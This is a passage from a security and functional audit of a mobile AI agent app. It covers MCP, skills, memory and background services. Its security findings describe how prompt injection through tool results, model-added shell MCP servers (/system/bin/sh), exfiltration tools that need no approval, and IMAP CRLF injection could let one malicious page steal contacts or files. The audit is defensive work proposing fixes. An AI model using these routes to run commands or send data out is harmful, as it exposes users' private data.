- `skill_create` lets an injected model persist instructions.
- Secondary reports describe hundreds of malicious skills on ClawHub ([eSecurity Planet](https://esecurityplanet.com/threats/hundreds-of-malicious-skills-found-in-openclaws-clawhub)); Hermes refuses ClawHub as a source (`apps/docs/content/en/user-guide/features/skills.md`, "Desktop install links").
Fix: deterministic scanner (port the rule groups of `tools/skills_guard.py`), native confirmation sheet showing full content, provenance + hash lockfile, check ClawHub `/skills/{slug}/scan` and `moderation` ([API](https://docs.openclaw.ai/clawhub/http-api.md)).

### S8. CRITICAL: the model can add MCP servers, including processes
`lib/tools/mcp_management_tools.dart:81` (tool), `:170-220`: for `transport=stdio` it builds an entry from model arguments, saves it and connects immediately; `services/mcp/mcp_transport.dart:292-304` runs `Process.start(command, args)` with the full parent environment. On Android, `command=/system/bin/sh` executes in the app UID outside the sandbox, with access to all app files. HTTP servers are added with no SSRF check or confirmation, and their tool descriptions then enter the prompt. Fix: remove `mcp_server_add` from the model (or make it open a prefilled settings sheet the user must confirm); remove host stdio on mobile or run it inside the sandbox.

### S9. Policy: Accessibility automation
The [Play AccessibilityService policy](https://support.google.com/googleplay/android-developer/answer/10964491?hl=en) says use that "enables an app to autonomously initiate, plan, and execute actions or decisions is strictly prohibited"; only verified accessibility tools are exempt and rule-based scripts are allowed; "assistants" are listed as not being accessibility tools. `ui_*` plus `agent_loop.dart:193-200` ("NEVER ask the user if you should continue ... NEVER give up") is the prohibited pattern, and it is also the worst possible instruction under prompt injection (screen text is attacker-controlled). Also restricted: `QUERY_ALL_PACKAGES`, `SYSTEM_ALERT_WINDOW`. Fix: `play` and `sideload` flavours; delete the autonomy rules; require approval before send/pay/delete/install.

### S10. Prompt injection via tool results
Results from web, browser, email, PDF, MCP, QR, contacts, calendar, clipboard, screen elements and channel messages are stored and replayed raw (`agent_loop.dart` tool message append). Combined with exfiltration paths that need no approval (`message`, `email_send`, `http_request`, `web_fetch` URL query, `open_external_uri`, `ui_type_text`), one malicious page can read contacts or files and send them out. Fix: untrusted wrapper (copy Hermes text and delimiter neutralisation), strip Unicode TAG characters U+E0000-E007F, and taint rule: once untrusted content is in the turn, R3/R4 tools require approval.

### S11. Images in tool results (functional and privacy)
- `camera_take_photo` returns base64 inside a text JSON (`tools/camera_tools.dart:69-75`). Default 1920 px photos exceed the cap (50,000 tokens = 200k chars); truncation leaves invalid JSON, so about 50k tokens of base64 garbage go to the model [size arithmetic verified; 400 KB photo = 546k chars].
- `openai_provider.dart:371,388-405` replaces image tool results with "[Screenshot captured successfully]", so OpenAI-compatible models never see camera or screen images. Only `anthropic_provider.dart:489-512` handles them.
- Base64 is persisted in transcripts and counted as text by the compaction estimator.
Fix: typed image parts, downscale to at most 1568 px, store file reference, per-provider placement (follow-up user image message for OpenAI-compatible).

### S12. Secrets and logs
- `McpServerEntry.bearerToken/headers/env` are plaintext in config JSON (`data/models/mcp_server_config.dart:18-33`); move to `SecureKeyStore`.
- `tools/sandbox_tools.dart:125-157` `debugPrint`s commands and stdout previews in release builds.
- ClawHub responses are logged at info level; PDF Gemini path puts the API key in the URL (`tools/pdf_tool.dart`, `?key=`) and returns `response.data` in errors. Use the `x-goog-api-key` header.
- Add a redaction pass over tool results and logs (Hermes `agent/redact*.py`).

### S13. Email
`services/email_service.dart`: folder, search query and username are interpolated into IMAP commands unescaped (`:136-145,250`), allowing CRLF command injection; `email_send` has no confirmation. Replace the hand-written client with `enough_mail` 3.0.4 ([pub.dev](https://pub.dev/packages/enough_mail), published 2026-12-25).

## 4. MCP client review

Reference: spec [2026-07-28 changelog](https://modelcontextprotocol.io/specification/2026-07-28/changelog) (previous 2025-11-25) and Hermes `apps/docs/content/en/user-guide/features/mcp.md`.

| Item | FlutterClaw | Spec / Hermes |
|---|---|---|
| Version | `2025-03-26` (`services/mcp/mcp_client.dart:27`), clientInfo `1.0` | Dual era: `server/discover` + stateless `_meta`, fall back to `initialize` (Hermes `tools/mcp/connection.py:1046-1085`) |
| Streamable HTTP response as SSE | **Broken**: `mcp_transport.dart:127-132` switches to legacy SSE, GETs `{url}/sse`, POSTs `{url}/messages` | A normal SSE response to POST must be read as the reply stream |
| Sessions/headers | no `Mcp-Session-Id`, no `MCP-Protocol-Version` | required by 2025 servers; 2026 requires `Mcp-Method`, `Mcp-Name` |
| Legacy SSE | ignores `endpoint` event; parser handles only single `data: ` lines (`:385`) | deprecated |
| OAuth | static bearer only | OAuth 2.1 + PKCE, iss validation, Client ID Metadata Documents, DCR deprecated; Hermes `auth: oauth`, device flow |
| Server requests (ping, elicitation, roots) | treated as notifications, never answered | 2025: elicitation; 2026: `input_required` results (MRTR). Hermes renders forms on its clarify surface |
| `tools/list_changed` | stream never subscribed | refresh; 2026 `subscriptions/listen` |
| Tasks | none | `io.modelcontextprotocol/tasks` extension (optional, later) |
| Resources/prompts | none | capability-aware utility tools |
| Results | images become the text `[Image: ... base64 encoded]` (`mcp_protocol.dart:153-154`); no `structuredContent` | pass images to vision; size budget |
| Reconnect | none; a JSON-RPC error (`McpClientException`) **disconnects the server permanently** (`mcp_client_manager.dart:92-95`), while real transport errors do not | backoff, keepalive, per-server timeouts |
| Filtering/trust | none | include/exclude, `trust`, tool costs and spend limits |
| Names | `tools/mcp_proxy_tool.dart:28`: tool part not sanitised, no 64-char cap; `app_providers.dart:802` `unregisterPrefix('mcp_{name}_')` also removes another server whose name extends it (`git` vs `git_hub`) | sanitise both, hash-suffix on overflow, track names per server id |
| stdio | unavailable on iOS; on Android there is no node/python on the host | drop, or run in sandbox |

Recommendation: replace the four hand-written files with [`mcp_dart`](https://pub.dev/packages/mcp_dart) 2.4.5 (2026-12-03). Its page states the default profile prefers 2026-07-28 and falls back, with Streamable HTTP, legacy SSE and an `OAuthClientProvider` on Flutter mobile; tasks are experimental there. Store tokens in secure storage (its examples use plaintext). The official [`dart_mcp`](https://pub.dev/packages/dart_mcp) is 0.5.2 (2026-06-29) and pre-dates the July revision. Run an interop test against servers of both eras before committing. Then: UI for OAuth sign-in and per-tool toggles, always defer MCP tools, wrap outputs as untrusted, pin a hash of each tool description and re-prompt when it changes.

## 5. Skills review

Format reference: [agentskills.io/specification](https://agentskills.io/specification).

| Requirement | Today (`services/skills_service.dart`) |
|---|---|
| Progressive disclosure: metadata (about 100 tokens) at start, body on activation (under 5,000), resources on demand | **All bodies of all enabled skills injected every turn** (`:337-346`); `agent_loop.dart:2118` reloads from disk each turn |
| `name` 1-64, lowercase/digits/hyphen, equals directory | not validated; frontmatter overrides directory (S2b) |
| `description` 1-1024 required | optional |
| `license`, `compatibility`, `metadata`, `allowed-tools` | ignored |
| YAML frontmatter | line splitter; no multiline, maps or lists; closing `---` found by substring search (`:279-283`) |
| `scripts/`, `references/`, `assets/` | only `SKILL.md` is downloaded; no way to read other files |

Functional bugs:
- Disabling a skill does not stick: `loadSkills` clears and recreates (`:126-133`), `enabled` is not persisted [verified]. Since the prompt getter reloads each turn, the UI toggle has no effect.
- `headless-browser` is in the bundled list (`:230`) but missing from `pubspec.yaml:132-135`, so it never loads [verified]. Its text also states a wrong `wait_ms` default.
- ClawHub install by URL: `owner/name` yields `skills/owner/name`, which the one-level loader never finds; the request path `/api/v1/skills/{slug}` also receives the slash unencoded. Parse owner and slug separately and use `GET /download` (zip) per the [HTTP API](https://docs.openclaw.ai/clawhub/http-api.md).

Target (Hermes model, `user-guide/features/skills.md`): system prompt holds `name: description (<=60 chars)` per skill, grouped by category; `skill_view(name, path?)` loads body or reference; `skill_manage(action)` with write approval; conditional visibility (`platforms`, `requires_toolsets`, `fallback_for_toolsets`); slash invocation `/name`; index frozen per session for caching; per-skill enabled list in config; use the `yaml` package (3.1.4). Bundle mobile-specific skills and compare names with Hermes bundled skills so behaviour is familiar.

## 6. Memory review

| | FlutterClaw | Hermes (`features/memory.md`, `tools/memory_tool.py`) |
|---|---|---|
| Stores | `memory/MEMORY.md`, `USER.md`, daily logs, no limits | MEMORY.md 2,200 chars, USER.md 1,375 chars, `§`-separated entries |
| Write API | `memory_write` appends to a daily log only; edits via generic file tools | one `memory` tool: add / patch / remove / batch, target memory or user, unique-substring match |
| Injection | everything, up to 150k chars, re-read every turn | frozen snapshot at session start |
| Safety | none | injection scan on write, optional write approval |
| Recall | `memory_search`: substring OR over `memory/*.md`, unranked, uncapped | `session_search` over past sessions |

Bug: `memory_write`'s description tells the model to "use write_file on MEMORY.md" (`tools/memory_tools.dart:187`), which writes `workspace/MEMORY.md`; the prompt and `memory_get` read `workspace/memory/MEMORY.md` (`agent_loop.dart:2083`, `memory_tools.dart:147`). Those memories are silently never read. Also, `memory/MEMORY.md` is listed in the injection order but the tool text calls it `MEMORY.md`.

Recommendation: adopt the Hermes `memory` contract and file layout (also lets a Hermes client show/edit memory), keep daily logs as an append-only journal outside the prompt (include at most today, capped), add `session_search` with SQLite FTS5 over transcripts, migrate any root `MEMORY.md` on upgrade. Confirm that the memory tools' workspace (`configManager.workspacePath`) matches the per-agent workspace used by the prompt (`agent_loop.dart:1984-1995`) for non-active agents.

## 7. Services: functional defects

| Sev | Where | Problem | Fix |
|---|---|---|---|
| P0 | `tools/device_tools.dart:30-35` | `device_status` returns constants (battery 85, charging, wifi); `BatteryService` and `ConnectivityService` exist | wire them |
| P0 | `AndroidManifest.xml` | no `ScheduledNotificationReceiver`/boot receiver, no `SCHEDULE_EXACT_ALARM`; `schedule_reminder` uses `exactAllowWhileIdle` (`device_tools.dart:211`) so it errors or never fires ([plugin README, AndroidManifest setup](https://pub.dev/packages/flutter_local_notifications)) | add receivers and permission, call `requestExactAlarmsPermission` |
| P0 | `MainActivity.kt:24`, manifest | Health Connect needs `FlutterFragmentActivity` and a permissions-rationale intent filter (health 13.3.1 README); READ_OXYGEN_SATURATION, WEIGHT, DISTANCE, EXERCISE missing while the tool offers those types; WRITE_STEPS declared unused | complete setup |
| P0 | `tools/subagent_tools.dart:51-60`, `core/agent/subagent_registry.dart:112` | `completionEvents` has **no listener** [verified by grep]; spawn results never reach the parent though the description promises it | subscribe in the agent core and enqueue a turn |
| P0 | `services/email_service.dart:112-133` | `await for` on the socket in every `_readResponse`; the second call throws "Stream has already been listened to" [pattern verified]; so `email_read`/`email_folders` always fail | use enough_mail |
| P0 | email and OAuth | no UI or tool creates an account or connection; `savePassword` (`email_service.dart:81`) is never called | build settings UI or remove the tools |
| P1 | `email_service.dart:47-48,183-190` | default port 587 with `ssl: true` (implicit TLS) fails; `imapSsl` ignored | STARTTLS on 587 |
| P1 | `services/cron_service.dart:132,217-230` | 60 s Dart timer only; no fire when app is killed or iOS suspends; `running` persisted before execution, so a crash leaves the job skipped forever; failed job keeps past `nextRunAt` and retries every minute (`:306`); sequential awaits | reset `running` on load, backoff, `workmanager` 0.10.11 / BGTaskScheduler for wake-ups |
| P1 | `app_providers.dart:1340-1380` | automation, geofence, watcher, heartbeat, plugins start only in the main isolate | one runtime owner |
| P1 | `ios/Runner/Info.plist` | BGTask identifiers `ai.flutterclaw.heartbeat/refresh` declared, no registration code found | register or remove |
| P1 | `services/geofence_service.dart` | foreground position stream, not OS geofencing; `:282-283` assigns then compares, so initial state is never persisted | native geofences |
| P1 | `services/event_bus.dart:148` | `replayUnprocessed` never called; prune never called [grep]; append-only log grows | bounded store |
| P1 | `services/hook_runner.dart:126` vs `services/plugin_service.dart:103,237` | `unregister` compares exact names, callers pass `plugin:id:*`; disabled/removed plugin hooks stay and duplicate | prefix match |
| P1 (battery) | `services/background_service.dart:281-284` | 5 s repeating wake, wake lock, auto-run on boot | event-driven; minutes-level only when needed |
| P1 (battery, App Review) | `services/ios_background_audio_service.dart:60-75` | silent looping audio to stay alive; guideline 2.5.4 rejection risk | remove; use push + BGTask |

iOS permission strings present: camera, microphone, speech, photo library, location (when-in-use and always), calendars, contacts, health. No `NSLocalNetworkUsageDescription` (needed for LAN gateway discovery/pairing) and no `NSPhotoLibraryAddUsageDescription` (needed if `save_to_gallery` writes).

## 8. Dead code and stubs

| Item | Evidence |
|---|---|
| `AnalyticsService`, `SecurityService` | referenced only by themselves |
| `secretsResolverProvider` / `SecretsResolver` | provider never read (`app_providers.dart:925`) |
| `registerHidden`, `promoteTools`, `tickTTL` | never called |
| `route_create/list` | no code publishes `channelMessage` events; only automation, watcher, cron, geofence publish [verified by grep]. Tool claims "Messages will be forwarded" |
| `action_center_*` | no UI reads the items [grep in `lib/ui`] |
| automation/watcher/geofence | no UI to view or delete rules |
| `PluginService` | `installFromPath` and `getPluginSkillsPrompt` never called |
| `agent_send` `sendMessageCallback` | passed (`app_providers.dart:654`), never invoked, so `agent_messages` is empty |
| `subagentRegistry.completionEvents` | no subscriber |
| Perplexity search | stub returning an error |
| `session_status`/`sessions_list` in isolate | stubs |
| `device_status` | mock |

## 9. Test coverage

Only `test/live_session_transcript_test.dart`, `test/operational_hardening_test.dart`, `test/widget_test.dart` (139 lines, 6 tests). Zero tests for tools, registry, scanner, SSRF, fs containment, skills, MCP, memory, cron, automation, email.

Add first (all runnable on host):
1. Path containment matrix for every tool that takes a path (the cases in `lab/fc-tools-services/app/test/bugs_test.dart` and `fix_test.dart`).
2. SSRF table test with fake resolver and redirect server.
3. Policy matrix: surface x tool x approval.
4. Schema budget test: fail if eager schemas exceed 3,500 tokens; every name matches `^[a-zA-Z0-9_-]{1,64}$`.
5. Skills: agentskills validation fixtures, enable persistence, asset list equals `assets/skills/*`.
6. MCP interop against fake servers (2025-06-18, 2025-11-25, 2026-07-28; JSON and SSE replies).
7. Cron with fake clock (DST, crash while running, one-shot failure).
8. Provider conformance for image tool results.
9. Android instrumentation: reminder fires, Health permission sheet.

## 10. Docs

`docs/tools.md` lists `list_shortcuts` (line 122), which is not registered, says `memory_write` writes MEMORY.md plus episodic (episodic only), and omits pdf, image_generate, tts, email, oauth, skills, MCP, automation, geofence, watch, spreadsheet, action center, web_browse, shell, QR, contacts create/update. `docs/playbooks/CRON_WORKFLOWS.md` and `HEARTBEAT.example.md` assume schedules run in the background, which the implementation does not guarantee. Generate the tool reference from the registry in CI.

## 11. Implementation order

| Order | Work | Effort |
|---|---|---|
| 1 | S0, S2, S2b, S3, S6, S8 hot-fixes | M |
| 2 | Tool contract v2: context, risk, availability, typed results, approval UI; one registry for both isolates | L |
| 3 | Toolsets + tool search; consolidate CRUD tools | L |
| 4 | SafeHttpClient, untrusted wrapping, taint rule | M |
| 5 | P0 broken features (section 7) or remove them from the catalog | L |
| 6 | MCP on mcp_dart with OAuth | L |
| 7 | Skills and memory to Hermes/agentskills model | L |
| 8 | Play/sideload flavours, phone_control redesign | M |
| 9 | Background scheduling rewrite, battery | XL |
| 10 | Tests and CI alongside each step | L |

## 12. Open questions

1. Is Google Play distribution required? It decides whether `ui_*` ships.
2. Should email/OAuth be built out or replaced by MCP connectors?
3. Is OpenClaw-style multi-agent management (8+ tools) still wanted given Hermes' profile + `delegate_task` model?
4. Does the sandbox mount the workspace such that it can create symlinks (raises S3 severity)?
5. Which Hermes `mobile_*` semantics (grants, async results) must be matched exactly in user-device mode? Coordinate with the gateway audit.
6. Device verification still needed: numeric-host resolution on bionic/Darwin, reminder delivery, Health Connect flow, Streamable HTTP against real servers.
